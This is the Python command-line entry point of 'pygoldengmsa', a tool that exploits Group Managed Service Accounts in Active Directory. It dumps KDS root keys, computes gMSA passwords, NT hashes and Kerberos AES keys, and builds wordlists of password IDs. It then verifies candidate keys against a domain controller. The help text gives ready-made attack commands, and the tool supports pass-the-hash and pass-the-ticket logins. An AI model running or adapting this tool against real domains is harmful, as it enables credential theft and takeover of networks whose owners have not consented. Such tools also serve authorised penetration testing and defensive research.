#!/usr/bin/env python3
"""
GoldenGMSA - Python Implementation
Tool for exploiting Group Managed Service Accounts (gMSA) in Active Directory.
Based on research by Yuval Gordon (@YuG0rd).

Usage:
    pygoldengmsa gmsainfo [options]
    pygoldengmsa kdsinfo [options]
    pygoldengmsa compute [options]
    pygoldengmsa wordlist [options]
    pygoldengmsa convert [options]

For more details, see README.md
"""

import argparse
import binascii
import logging
import sys
import traceback

from golden_gmsa.config import KDS_ROOT_KEY_DATA_SIZE_DEFAULT
from golden_gmsa.gmsa_account import GmsaAccount
from golden_gmsa.gmsa_password import GmsaPassword
from golden_gmsa.ldap_utils import LdapConnection, LdapUtils
from golden_gmsa.msds_managed_password_id import MsdsManagedPasswordId
from golden_gmsa.root_key import RootKey
from golden_gmsa.wordlist import write_wordlist


def setup_logging():
    """Configure application logging."""
    logging.basicConfig(
        level=logging.WARNING, format="%(asctime)s - %(levelname)s - %(message)s"
    )


def process_gmsa_info(args):
    """Process the gmsainfo command."""
    print()
    try:
        domain_name = (
            args.domain.lower() if args.domain else LdapUtils.get_current_domain()
        )
        if domain_name:
            domain_name = domain_name.lower()

        if args.sid:
            gmsa = GmsaAccount.get_gmsa_account_by_sid(domain_name, args.sid)
            if gmsa:
                print(gmsa.to_string())
            else:
                print(f"gMSA with SID {args.sid} not found in domain {domain_name}")
        else:
            gmsa_accounts = GmsaAccount.find_all_gmsa_accounts_in_domain(domain_name)
            for gmsa in gmsa_accounts:
                print(gmsa.to_string())

    except Exception as ex:
        print(f"ERROR: {ex}")
        if args.verbose:
            traceback.print_exc()


def process_kds_info(args):
    """Process the kdsinfo command."""
    print()
    try:
        forest_name = (
            args.forest.lower() if args.forest else LdapUtils.get_current_forest()
        )
        if forest_name:
            forest_name = forest_name.lower()

        if args.guid:
            root_key = RootKey.get_root_key_by_guid(forest_name, args.guid)
            if root_key is None:
                print(f"KDS root key with ID {args.guid} not found")
            else:
                print(root_key.to_string())
        else:
            root_keys = RootKey.get_all_root_keys(forest_name)
            for root_key in root_keys:
                print(root_key.to_string())

    except Exception as ex:
        print(f"ERROR: {ex}")
        if args.verbose:
            traceback.print_exc()


def build_root_key(kdskey: str, cn_hint: str, verbose: bool = False) -> RootKey | None:
    """Build a RootKey from the --kdskey value.

    Accepts either the full serialized root key blob (as printed by kdsinfo)
    or the raw base64 msKds-RootKeyData attribute value (e.g. dumped via
    bloodyAD). For raw key data, the GUID (cn_hint) is taken from the password
    ID the key was used with, and the remaining msKds-* attributes get their
    standard AD defaults.

    Returns None on error (message already printed).
    """
    import base64

    kdskey_clean = kdskey.strip().replace("\n", "").replace("\r", "").replace(" ", "")
    if not kdskey_clean:
        print("ERROR: Provided KDS key is empty")
        return None
    try:
        root_key_bytes = base64.b64decode(kdskey_clean)
    except binascii.Error as e:
        print(f"ERROR: Invalid Base64 format for KDS key: {e}")
        if verbose:
            traceback.print_exc()
        return None
    if not root_key_bytes:
        print("ERROR: Decoded KDS key is empty")
        return None

    if len(root_key_bytes) == KDS_ROOT_KEY_DATA_SIZE_DEFAULT:
        print(
            f"KDS key provided as raw msKds-RootKeyData ({len(root_key_bytes)} bytes); "
            f"using standard KDS defaults and GUID {cn_hint} from the password ID"
        )
        return RootKey(raw_key_data=root_key_bytes, cn=cn_hint)

    try:
        return RootKey(root_key_bytes=root_key_bytes)
    except ValueError as e:
        print(f"ERROR: {e}")
        if verbose:
            traceback.print_exc()
        return None


def process_compute(args):
    """Process the compute command."""
    print()
    try:
        if args.pwdid_file:
            process_compute_pwdid_file(args)
            return
        if args.verify:
            print()
            print("ERROR: --verify requires --pwdid-file (wordlist mode)")
            return

        if not args.sid:
            raise ValueError("--sid argument is required")

        domain_name = ""
        forest_name = ""

        # Online mode (requires privileged access)
        if not args.kdskey or not args.pwdid:
            if not args.forest:
                forest_name = LdapUtils.get_current_forest()
            else:
                forest_name = args.forest
            if forest_name:
                forest_name = forest_name.lower()

            if not args.domain:
                domain_name = LdapUtils.get_current_domain()
            else:
                domain_name = args.domain
            if domain_name:
                domain_name = domain_name.lower()

        pwd_id = None
        root_key = None

        if not args.pwdid:
            pwd_id = MsdsManagedPasswordId.get_managed_password_id_by_sid(
                domain_name, args.sid
            )
        else:
            import base64

            pwd_id_bytes = base64.b64decode(args.pwdid)
            pwd_id = MsdsManagedPasswordId(pwd_id_bytes)

        if pwd_id is None:
            print(f"Failed to locate managed password ID for SID {args.sid}")
            return

        if not args.kdskey:
            root_key = RootKey.get_root_key_by_guid(
                forest_name, pwd_id.root_key_identifier
            )
        else:
            root_key = build_root_key(
                args.kdskey, pwd_id.root_key_identifier, args.verbose
            )
            if (
                root_key is not None
                and root_key.cn.lower() != pwd_id.root_key_identifier.lower()
            ):
                print(
                    "WARNING: KDS root key GUID "
                    f"({root_key.cn}) does not match the GUID embedded in the "
                    f"password ID ({pwd_id.root_key_identifier}); computed "
                    "passwords will be wrong"
                )

        if root_key is None:
            print(f"Failed to locate KDS root key with ID {pwd_id.root_key_identifier}")
            return

        # Retrieve gMSA account info for display
        gmsa_account = None
        try:
            if domain_name:
                gmsa_account = GmsaAccount.get_gmsa_account_by_sid(
                    domain_name, args.sid
                )
        except:
            pass  # Ignore if we can't retrieve info (e.g. offline mode)

        pwd_bytes = GmsaPassword.get_password(
            args.sid, root_key, pwd_id, domain_name, forest_name
        )

        # Display account info if available
        if gmsa_account:
            print(f"gMSA Account:\t\t{gmsa_account.sam_account_name}")
            print(f"SID:\t\t\t{args.sid}")

        # The password blob is 256 bytes from the KDF output.
        # NT hash = MD4 of the FULL 256-byte blob.
        # Note: gMSADumper uses [:-2] because the msDS-ManagedPassword blob has a null terminator,
        # but raw KDF output does not — so we hash the complete blob.
        if len(pwd_bytes) >= 2:
            from Crypto.Hash import MD4

            nt_hash_obj = MD4.new()
            nt_hash_obj.update(pwd_bytes)
            nt_hash = nt_hash_obj.hexdigest()

            print(f"NT Hash:\t\t{nt_hash}")

            # Format for nxc/impacket with empty LM hash (standard format)
            lm_hash_empty = "aad3b435b51404eeaad3b435b51404ee"
            print(f"NT Hash (LM:NT):\t{lm_hash_empty}:{nt_hash}")

        import base64

        print(f"Password Blob (Base64):\t{base64.b64encode(pwd_bytes).decode('utf-8')}")

        # Derive Kerberos AES keys when the gMSA account name and domain are
        # known (needed for the machine-account salt). The account name comes
        # from the LDAP lookup (gmsa_account) first; fall back to -u only in
        # offline mode where no LDAP lookup happened. Note that -u is normally
        # the LDAP auth identity, not the gMSA name, so it is only used as a
        # last resort.
        aes_username = (
            gmsa_account.sam_account_name if gmsa_account else None
        ) or args.username
        aes_domain = domain_name or args.domain
        if aes_username and aes_domain:
            if not aes_username.endswith("$"):
                print(
                    f"NOTE: username '{aes_username}' does not end with '$' — "
                    "AES keys use the machine-account salt convention"
                )
            from golden_gmsa.convert import (
                build_machine_salt,
                password_blob_to_aes128_key,
                password_blob_to_aes256_key,
            )

            salt = build_machine_salt(aes_username, aes_domain)
            aes256 = password_blob_to_aes256_key(pwd_bytes, salt)
            aes128 = password_blob_to_aes128_key(pwd_bytes, salt)
            print(f"AES-256 Key:\t\t{aes256}")
            print(f"AES-128 Key:\t\t{aes128}")
            if args.verbose:
                print(f"Kerberos salt:\t\t{salt}")
        else:
            print(
                "NOTE: pass -u <gmsa$ account> and -d <domain> to also output "
                "AES-256/AES-128 keys"
            )

    except Exception as ex:
        print(f"ERROR: {ex}")
        if args.verbose:
            traceback.print_exc()


def process_compute_pwdid_file(args):
    """Process the compute command against a password ID wordlist file.

    Computes an offline NT hash for every msds-ManagedPasswordID candidate
    in the file (e.g. produced by the wordlist command) using the provided
    KDS root key. Results are written one hash per line, preserving the
    candidate order of the input file.
    """
    import base64

    from Crypto.Hash import MD4

    if not args.kdskey:
        print("ERROR: --kdskey is required with --pwdid-file (offline mode)")
        return

    if args.pwdid:
        print("ERROR: --pwdid and --pwdid-file are mutually exclusive")
        return

    try:
        with open(args.pwdid_file, "r", encoding="utf-8") as f:
            candidates = [
                line.strip()
                for line in f
                if line.strip() and not line.strip().startswith("#")
            ]
    except OSError as e:
        print(f"ERROR: Failed to read {args.pwdid_file}: {e}")
        return

    if not candidates:
        print(f"ERROR: No password ID candidates found in {args.pwdid_file}")
        return

    # All candidates embed the same root key GUID: use it for the KDS key
    try:
        cn_hint = MsdsManagedPasswordId(
            base64.b64decode(candidates[0])
        ).root_key_identifier
    except Exception as e:
        print(
            f"ERROR: First candidate in {args.pwdid_file} is not a valid "
            f"password ID: {e}"
        )
        return

    root_key = build_root_key(args.kdskey, cn_hint, args.verbose)
    if root_key is None:
        return
    if root_key.cn.lower() != cn_hint.lower():
        print(
            f"WARNING: KDS root key GUID ({root_key.cn}) does not match the "
            f"GUID embedded in the password ID candidates ({cn_hint}); "
            "computed passwords will be wrong"
        )

    # The GKE domain/forest names do not affect the derived password,
    # they are only carried through for display consistency
    domain_name = args.domain or ""
    forest_name = args.forest or ""

    # AES key derivation needs the machine-account principal for the salt
    if (args.hash_type != "ntlm" or args.verify) and (
        not args.username or not args.domain
    ):
        print(
            "ERROR: --username (-u) and --domain (-d) are required for "
            + (
                "AES output (the Kerberos salt is built from them)"
                if args.hash_type != "ntlm"
                else "--verify (the Kerberos principal is built from them)"
            )
        )
        return
    if (args.hash_type != "ntlm" or args.verify) and not args.username.endswith("$"):
        print(
            f"ERROR: username {args.username} does not end with '$' "
            "(gMSA sAMAccountNames are machine accounts)"
        )
        return
    if args.verify and not args.dc_ip:
        print("ERROR: --verify requires --dc-ip (the KDC to send AS-REQs to)")
        return

    from golden_gmsa.convert import (
        build_machine_salt,
        password_blob_to_aes128_key,
        password_blob_to_aes256_key,
    )

    salt = (
        build_machine_salt(args.username, domain_name)
        if args.hash_type != "ntlm"
        else None
    )

    # (candidate, key) pairs: the candidate is kept so the winner of the
    # --verify pass can be tied back to its password ID line
    pairs = []
    failed = 0

    for candidate in candidates:
        try:
            pwd_id = MsdsManagedPasswordId(base64.b64decode(candidate))
            pwd_bytes = GmsaPassword.get_password(
                args.sid, root_key, pwd_id, domain_name, forest_name
            )
            if args.hash_type == "aes256":
                key = password_blob_to_aes256_key(pwd_bytes, salt)
            elif args.hash_type == "aes128":
                key = password_blob_to_aes128_key(pwd_bytes, salt)
            else:
                nt_hash_obj = MD4.new()
                nt_hash_obj.update(pwd_bytes)
                key = nt_hash_obj.hexdigest()
            pairs.append((candidate, key))
        except Exception:
            failed += 1
            if args.verbose:
                traceback.print_exc()

    if not pairs:
        print("ERROR: Failed to compute any candidate password")
        return

    if args.output:
        output_file = args.output
    else:
        suffix = {"ntlm": "_hashes", "aes256": "_aes256keys", "aes128": "_aes128keys"}[
            args.hash_type
        ]
        if args.pwdid_file.lower().endswith(".txt"):
            output_file = args.pwdid_file[:-4] + suffix + ".txt"
        else:
            output_file = args.pwdid_file + suffix + ".txt"

    with open(output_file, "w", encoding="utf-8") as writer:
        writer.writelines(key + "\n" for _, key in pairs)

    lm_hash_empty = "aad3b435b51404eeaad3b435b51404ee"

    print(f"SID:\t\t\t{args.sid}")
    if args.hash_type != "ntlm":
        print(f"Principal:\t\t{domain_name}\\{args.username}")
        print(f"Salt:\t\t\t{salt}")
    print(f"Hash type:\t\t{args.hash_type}")
    print(f"Candidates computed:\t{len(pairs)} of {len(candidates)} (failed: {failed})")
    print(f"Unique keys:\t\t{len(set(key for _, key in pairs))}")
    print(f"Keys written to:\t{output_file}")
    if args.hash_type == "ntlm":
        print(f"Sample (LM:NT):\t{lm_hash_empty}:{pairs[0][1]}")
    else:
        print(f"Sample ({args.hash_type}):{pairs[0][1]}")
    print()

    if args.verify:
        verify_candidates(args, pairs, root_key, domain_name, forest_name, salt)
        return

    if args.hash_type == "ntlm":
        print("Each output line holds the NT hash (MD4 of the 256-byte password blob)")
        print("of one candidate, in the same order as the input file. Verify by")
        print("attempting authentication with each candidate hash (pass-the-hash).")
    else:
        print(f"Each output line holds the Kerberos {args.hash_type} key of one")
        print("candidate, in the same order as the input file. The key derives")
        print("from the candidate password blob via the RFC 3962 string-to-key")
        print("function with the machine-account salt. Verify the correct key by")
        print("attempting Kerberos over-pass-the-hash authentication with it.")


def verify_candidates(args, pairs, root_key, domain_name, forest_name, salt):
    """Verify every candidate key against the KDC with AS-REQ pre-auth."""
    import base64 as b64

    from golden_gmsa.convert import (
        build_machine_salt,
        password_blob_to_aes128_key,
        password_blob_to_aes256_key,
        password_blob_to_ntlm_hash,
    )
    from golden_gmsa.verify import KerberosError, verify_candidate

    print(
        f"[*] Verifying {len(pairs)} candidate {args.hash_type} keys against "
        f"{args.dc_ip} (Kerberos AS-REQ pre-authentication)"
    )
    print("    (each attempt is a failed/pre-auth logon on the DC)")

    found_index = None
    try:
        for i, (_, key) in enumerate(pairs):
            print(f"\r    candidate {i + 1}/{len(pairs)}", end="", flush=True)
            if verify_candidate(
                args.username, args.domain, key, args.hash_type, args.dc_ip
            ):
                found_index = i
                break
    except KerberosError as ex:
        print()
        print(f"ERROR: Kerberos error during verification: {ex.getErrorString()}")
        if args.verbose:
            traceback.print_exc()
        return
    except (OSError, ValueError) as ex:
        print()
        print(
            f"ERROR: verification aborted at candidate {i + 1}: {ex}. "
            "Check --dc-ip, --username and --domain"
        )
        if args.verbose:
            traceback.print_exc()
        return
    print()

    if found_index is None:
        print(f"[-] None of the {len(pairs)} candidate keys was accepted by the KDC")
        print(
            "    Check that the username, domain, root key GUID and the "
            "wordlist domain/forest match the target gMSA"
        )
        return

    candidate, key = pairs[found_index]

    # Full hash set of the winning candidate
    try:
        pwd_id = MsdsManagedPasswordId(b64.b64decode(candidate))
        pwd_bytes = GmsaPassword.get_password(
            args.sid, root_key, pwd_id, domain_name, forest_name
        )
        ntlm = password_blob_to_ntlm_hash(pwd_bytes)
        aes256 = password_blob_to_aes256_key(
            pwd_bytes, build_machine_salt(args.username, domain_name)
        )
        aes128 = password_blob_to_aes128_key(
            pwd_bytes, build_machine_salt(args.username, domain_name)
        )
    except Exception:
        ntlm = aes256 = aes128 = None

    lm_hash_empty = "aad3b435b51404eeaad3b435b51404ee"

    print()
    print("[V] Correct candidate found!")
    print()
    print(f"Candidate line:\t\t{found_index + 1} of {args.pwdid_file}")
    print(f"Password ID (base64):\t{candidate}")
    if ntlm:
        print(f"NTLM Hash:\t\t{ntlm}")
        print(f"NTLM Hash (LM:NT):\t{lm_hash_empty}:{ntlm}")
        print(f"AES-256 Key:\t\t{aes256}")
        print(f"AES-128 Key:\t\t{aes128}")


def process_convert(args):
    """Process the convert command: password blob to NTLM and AES keys."""
    import base64

    from golden_gmsa.convert import convert_password_blob

    print()
    try:
        if not args.username or not args.domain:
            print(
                "ERROR: --username (-u) and --domain (-d) are required to "
                "convert a password blob to AES keys"
            )
            print(
                "Example: pygoldengmsa convert -b <base64 password blob> -u svc_sql$ -d domain.local"
            )
            return

        if not args.username.endswith("$"):
            print(
                f"ERROR: username {args.username} does not end with '$' "
                "(gMSA sAMAccountNames are machine accounts)"
            )
            return

        result = convert_password_blob(args.username, args.domain, args.blob)

        print(f"{args.domain}\\{args.username}")
        print(f"NTLM Hash:\t\t{result['ntlm_hash']}")
        print(f"AES-256 Key:\t\t{result['aes256_key']}")
        print(f"AES-128 Key:\t\t{result['aes128_key']}")
        if args.verbose:
            print(f"Kerberos salt:\t\t{result['salt']}")

    except base64.binascii.Error as e:
        print(f"ERROR: Invalid Base64 format for password blob: {e}")
        if args.verbose:
            traceback.print_exc()
    except Exception as ex:
        print(f"ERROR: {ex}")
        if args.verbose:
            traceback.print_exc()


def process_wordlist(args):
    """Process the wordlist command."""
    print()
    try:
        if not args.domain or not args.forest:
            print(
                "ERROR: --domain (-d) and --forest (-f) are required "
                "to generate a password ID wordlist"
            )
            return

        filename = write_wordlist(args.domain, args.forest, args.guid)

        print()
        print(f"[V] Golden DMSA - Created file - {filename} for the key id {args.guid}")
        print()

    except Exception as ex:
        print(f"ERROR: {ex}")
        if args.verbose:
            traceback.print_exc()


def add_common_args(subparser):
    """Add shared authentication and global flags to a subparser.

    This allows the pattern: pygoldengmsa <command> [positional] [flags]
    instead of requiring global flags before the command.
    """
    subparser.add_argument(
        "--verbose", "-v", action="store_true", help="Enable verbose debug output"
    )

    auth_group = subparser.add_argument_group("Authentication")
    auth_group.add_argument(
        "-u",
        "--username",
        type=str,
        help="Username (format: user@domain.com or DOMAIN\\user)",
    )
    auth_group.add_argument("-p", "--password", type=str, help="Password")
    auth_group.add_argument("-d", "--domain", type=str, help="Domain/DC to query")
    auth_group.add_argument("-f", "--forest", type=str, help="Forest to query")
    auth_group.add_argument("--dc-ip", type=str, help="Domain controller IP address")
    auth_group.add_argument(
        "--use-ssl", action="store_true", help="Use LDAPS (port 636)"
    )

    adv_group = subparser.add_argument_group("Advanced Authentication (PTH/PTT)")
    adv_group.add_argument(
        "--nt-hash",
        "--nthash",
        type=str,
        help="NT hash for Pass-the-Hash (format: 32 hex chars)",
    )
    adv_group.add_argument(
        "--lm-hash",
        "--lmhash",
        type=str,
        help="LM hash for Pass-the-Hash (optional, default: empty)",
    )
    adv_group.add_argument(
        "--aes-key", "--aeskey", type=str, help="AES key for Kerberos authentication"
    )
    adv_group.add_argument(
        "--ccache", type=str, help="Kerberos ccache file for Pass-the-Ticket"
    )
    adv_group.add_argument(
        "--use-kerberos",
        "--kerberos",
        action="store_true",
        help="Force Kerberos authentication",
    )


def main():
    """Main application entry point."""
    setup_logging()

    parser = argparse.ArgumentParser(
        description="GoldenGMSA - Exploit Group Managed Service Accounts (gMSA) in Active Directory",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:

# Enumerate all gMSA accounts
pygoldengmsa gmsainfo -u user@domain.local -p Pass -d domain.local --dc-ip 10.0.0.1

# Query a specific gMSA by SID
pygoldengmsa gmsainfo S-1-5-21-2183999363-403723741-3725858571 -u user@domain.local -p Pass -d domain.local

# Dump all KDS Root Keys
pygoldengmsa kdsinfo -u user@domain.local -p Pass -d domain.local --dc-ip 10.0.0.1

# Dump a specific KDS Root Key
pygoldengmsa kdsinfo --guid 46e5b8b9-ca57-01e6-e8b9-fbb267e4adeb -u user@domain.local -p Pass -d domain.local

# Compute gMSA password (online mode)
pygoldengmsa compute S-1-5-21-2183999363-403723741-3725858571 -u user@domain.local -p Pass -d domain.local

# Compute gMSA password (offline mode)
pygoldengmsa compute S-1-5-21-2183999363-403723741-3725858571 \\
    --kdskey AQAAALm45UZXyuYB6Ln7smfkresAAAA... \\
    --pwdid AQAAAEtEU0sCAAAAaAEAABAAAAADAAAA...

# Generate msds-ManagedPasswordID wordlist for a KDS root key
pygoldengmsa wordlist -g f06c3c8d-b2c2-4cc6-9a1a-8b3b3c82b9f0 \\
    -d domain.local -f domain.local

# Compute NT hashes for every wordlist candidate (offline)
pygoldengmsa compute S-1-5-21-2183999363-403723741-3725858571 \\
    --kdskey AQAAALm45UZXyuYB6Ln7smfkresAAAA... \\
    --pwdid-file f06c3c8d-b2c2-4cc6-9a1a-8b3b3c82b9f0.txt

# Compute Kerberos AES-256 keys for every wordlist candidate (offline)
pygoldengmsa compute S-1-5-21-2183999363-403723741-3725858571 \\
    --kdskey AQAAALm45UZXyuYB6Ln7smfkresAAAA... \\
    --pwdid-file f06c3c8d-b2c2-4cc6-9a1a-8b3b3c82b9f0.txt \\
    --hash-type aes256 -u svc_sql$ -d domain.local

# Compute AES-256 keys and identify the correct one against the KDC
pygoldengmsa compute S-1-5-21-2183999363-403723741-3725858571 \\
    --kdskey AQAAALm45UZXyuYB6Ln7smfkresAAAA... \\
    --pwdid-file f06c3c8d-b2c2-4cc6-9a1a-8b3b3c82b9f0.txt \\
    --hash-type aes256 --verify -u svc_sql$ -d domain.local --dc-ip 10.0.0.1

# Convert a gMSA password blob to NTLM and Kerberos AES keys
pygoldengmsa convert -b DNcfjC58...<base64 password blob>... \\
    -u svc_sql$ -d domain.local
        """,
    )

    subparsers = parser.add_subparsers(dest="command", help="Available commands")

    # gmsainfo command
    gmsa_parser = subparsers.add_parser(
        "gmsainfo", help="Query gMSA account information"
    )
    gmsa_parser.add_argument(
        "sid", nargs="?", type=str, help="SID of the gMSA to query (optional)"
    )
    add_common_args(gmsa_parser)

    # kdsinfo command
    kds_parser = subparsers.add_parser("kdsinfo", help="Query KDS Root Key information")
    kds_parser.add_argument(
        "-g", "--guid", type=str, help="GUID of the KDS Root Key object"
    )
    add_common_args(kds_parser)

    # compute command
    compute_parser = subparsers.add_parser("compute", help="Compute gMSA passwords")
    compute_parser.add_argument("sid", type=str, help="SID of the gMSA account")
    compute_parser.add_argument(
        "-k",
        "--kdskey",
        type=str,
        help="Base64 KDS root key: either the serialized blob from 'kdsinfo', or the "
        "raw base64 msKds-RootKeyData attribute value (e.g. dumped via bloodyAD); "
        "for raw key data the root key GUID is taken from the password ID",
    )
    compute_parser.add_argument(
        "--pwdid",
        type=str,
        help="Base64-encoded msds-ManagedPasswordID attribute value",
    )
    compute_parser.add_argument(
        "--pwdid-file",
        type=str,
        help="Path to a file with base64 msds-ManagedPasswordID candidates, one per line "
        "(e.g. generated by the wordlist command); computes an NT hash for every candidate "
        "(requires --kdskey)",
    )
    compute_parser.add_argument(
        "-o",
        "--output",
        type=str,
        help="Output file for the hashes computed with --pwdid-file "
        "(default: <pwdid-file>_hashes.txt / _aes256keys.txt / _aes128keys.txt)",
    )
    compute_parser.add_argument(
        "--hash-type",
        type=str,
        choices=["ntlm", "aes256", "aes128"],
        default="ntlm",
        help="Hash type written to the output file with --pwdid-file: NTLM hashes "
        "(default), or Kerberos AES-256/AES-128 keys (recommended for recent "
        "Windows Server versions; requires -u sAMAccountName$ and -d domain)",
    )
    compute_parser.add_argument(
        "--verify",
        action="store_true",
        help="After computing the output file, verify every candidate key online "
        "against the KDC (--dc-ip) with Kerberos AS-REQ pre-authentication and "
        "report the winning candidate; requires --pwdid-file, -u and -d",
    )
    add_common_args(compute_parser)

    # wordlist command
    wordlist_parser = subparsers.add_parser(
        "wordlist",
        help="Generate msds-ManagedPasswordID wordlist (offline password cracking)",
    )
    wordlist_parser.add_argument(
        "-g",
        "--guid",
        type=str,
        required=True,
        help="GUID of the KDS Root Key (rkl), e.g. f06c3c8d-b2c2-4cc6-9a1a-8b3b3c82b9f0",
    )
    add_common_args(wordlist_parser)

    # convert command
    convert_parser = subparsers.add_parser(
        "convert",
        help="Convert a gMSA password blob to NTLM and Kerberos AES keys",
    )
    convert_parser.add_argument(
        "-b",
        "--blob",
        type=str,
        required=True,
        help="Base64-encoded gMSA password blob (as printed by the compute command)",
    )
    add_common_args(convert_parser)

    # Parse arguments with case-insensitive command normalization
    raw_args = sys.argv[1:]

    # Normalize command (first argument) to lowercase if it's a valid command
    valid_commands = ["gmsainfo", "kdsinfo", "compute", "wordlist", "convert"]
    if raw_args and raw_args[0].lower() in [cmd.lower() for cmd in valid_commands]:
        raw_args[0] = raw_args[0].lower()

    args = parser.parse_args(raw_args if raw_args else sys.argv[1:])

    # Normalize command to lowercase (case-insensitive)
    if args.command:
        args.command = args.command.lower()

    if not args.command:
        parser.print_help()
        return

    try:
        ldap_conn = None

        # Normalize domain and forest to lowercase
        if args.domain:
            args.domain = args.domain.lower()
        if args.forest:
            args.forest = args.forest.lower()

        # Check if any authentication method is provided
        has_auth = (
            args.password
            or getattr(args, "nt_hash", None)
            or getattr(args, "ccache", None)
            or getattr(args, "aes_key", None)
            or getattr(args, "use_kerberos", False)
        )

        if args.username and has_auth:
            domain = args.domain or args.forest
            if not domain:
                print("ERROR: --domain or --forest required with --username")
                sys.exit(1)

            # Determine authentication method
            auth_method = "password"
            if hasattr(args, "nt_hash") and args.nt_hash:
                auth_method = "Pass-the-Hash"
            elif hasattr(args, "ccache") and args.ccache:
                auth_method = "Pass-the-Ticket"
            elif hasattr(args, "aes_key") and args.aes_key:
                auth_method = "Kerberos (AES)"
            elif hasattr(args, "use_kerberos") and args.use_kerberos:
                auth_method = "Kerberos"

            print(f"Authenticating to domain {domain} ({auth_method})...")
            ldap_conn = LdapConnection(
                domain=domain,
                username=args.username,
                password=args.password,
                use_ssl=args.use_ssl,
                dc_ip=args.dc_ip,
                nt_hash=getattr(args, "nt_hash", None),
                lm_hash=getattr(args, "lm_hash", None),
                aes_key=getattr(args, "aes_key", None),
                ccache=getattr(args, "ccache", None),
                use_kerberos=getattr(args, "use_kerberos", False),
            )
            ldap_conn.connect()
            LdapUtils.set_connection(ldap_conn)
            print(f"Connected to domain {domain}\\n")

        if args.command == "gmsainfo":
            process_gmsa_info(args)
        elif args.command == "kdsinfo":
            process_kds_info(args)
        elif args.command == "compute":
            process_compute(args)
        elif args.command == "wordlist":
            process_wordlist(args)
        elif args.command == "convert":
            process_convert(args)
        else:
            print(f"Unknown command: {args.command}")
            parser.print_help()

        if ldap_conn:
            ldap_conn.disconnect()

    except KeyboardInterrupt:
        print("\\nInterrupted by user")
        sys.exit(1)
    except Exception as ex:
        print(f"Fatal error: {ex}")
        if args.verbose:
            traceback.print_exc()
        sys.exit(1)


if __name__ == "__main__":
    main()
